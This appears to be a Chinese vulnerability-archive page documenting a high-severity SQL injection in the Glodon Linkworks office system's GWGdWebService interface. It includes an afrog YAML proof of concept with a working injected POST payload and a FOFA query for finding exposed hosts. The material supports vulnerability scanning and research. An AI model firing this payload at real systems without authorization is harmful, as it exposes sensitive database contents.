---
title: 'glodon-linkworks-gwgdwebservice-sqli: 广联达 Linkworks GWGdWebService SQL 注入'
cve: ''
severity: 高危
type: ''
vendor: 广联达
product: glodon-linkworks-gwgdwebservice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/glodon-linkworks-gwgdwebservice-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Nnzk8EysYFGaac-ZCXTzZf_DAV0B4-hvtg0kvPwoJH_19WIX3KwKThuDqsSiKke_Dqtwe1lxLr9tLke39Uu7D7BDaFRItyM9souwse-1l0Ztmy8VeOR7f6QLYdTZH3Ugog4
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BEOA/%E5%B9%BF%E8%81%94%E8%BE%BE-linkworks-gwgdwebservice%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2432939.html
- https://cn-sec.com/archives/2418550.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-58350
- https://blog.csdn.net/qq_36618918/article/details/135915705
- https://developer.aliyun.com/article/1333017
- https://github.com/zan8in/pocwiki
- https://s4e.io/tools/glodon-linkworks-gwgdwebservice-sql-injection-scanner
- https://cn-sec.com/archives/tag/linkworks
---

# glodon-linkworks-gwgdwebservice-sqli: 广联达 Linkworks GWGdWebService SQL 注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Nnzk8EysYFGaac-ZCXTzZf_DAV0B4-hvtg0kvPwoJH_19WIX3KwKThuDqsSiKke_Dqtwe1lxLr9tLke39Uu7D7BDaFRItyM9souwse-1l0Ztmy8VeOR7f6QLYdTZH3Ugog4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：glodon-linkworks-gwgdwebservice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

广联达 Linkworks办公OA GWGdWebService接口存在SQL注入漏洞，发送请求包后可以获取数据库中的敏感信息fofa: header="Services/Identification/login.ashx" || banner="Services/Identification/login.ashx"

## PoC

```yaml
id: glodon-linkworks-gwgdwebservice-sqli

info:
  name: 广联达 Linkworks GWGdWebService SQL 注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    广联达 Linkworks办公OA GWGdWebService接口存在SQL注入漏洞，发送请求包后可以获取数据库中的敏感信息
    fofa: header="Services/Identification/login.ashx" || banner="Services/Identification/login.ashx"
  reference:
    - https://github.com/zan8in/pocwiki/blob/main/%E5%B9%BF%E8%81%94%E8%BE%BE-linkworks-gwgdwebservice%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: glodon,sqli
  created: 2024/02/01

rules:
  r0:
    request:
      method: POST
      path: /Org/service/Service.asmx/GetUserByEmployeeCode
      body: employeeCode=1'-1/user--'&EncryptData=1
    expression: response.status == 500 && response.body.bcontains(b'在将 nvarchar 值') && response.body.bcontains(b'转换成数据类型 int 时失败')
expression: r0()
```

独立文件：[`pocs/2025/2025_glodon-linkworks-gwgdwebservice-sqli-广联达-linkworks-gwgdwebservice-sql-注入.yaml`](../../pocs/2025/2025_glodon-linkworks-gwgdwebservice-sqli-广联达-linkworks-gwgdwebservice-sql-注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/glodon-linkworks-gwgdwebservice-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BEOA/%E5%B9%BF%E8%81%94%E8%BE%BE-linkworks-gwgdwebservice%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2432939.html
- https://cn-sec.com/archives/2418550.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-58350
- https://blog.csdn.net/qq_36618918/article/details/135915705
- https://developer.aliyun.com/article/1333017
- https://github.com/zan8in/pocwiki
- https://s4e.io/tools/glodon-linkworks-gwgdwebservice-sql-injection-scanner
- https://cn-sec.com/archives/tag/linkworks
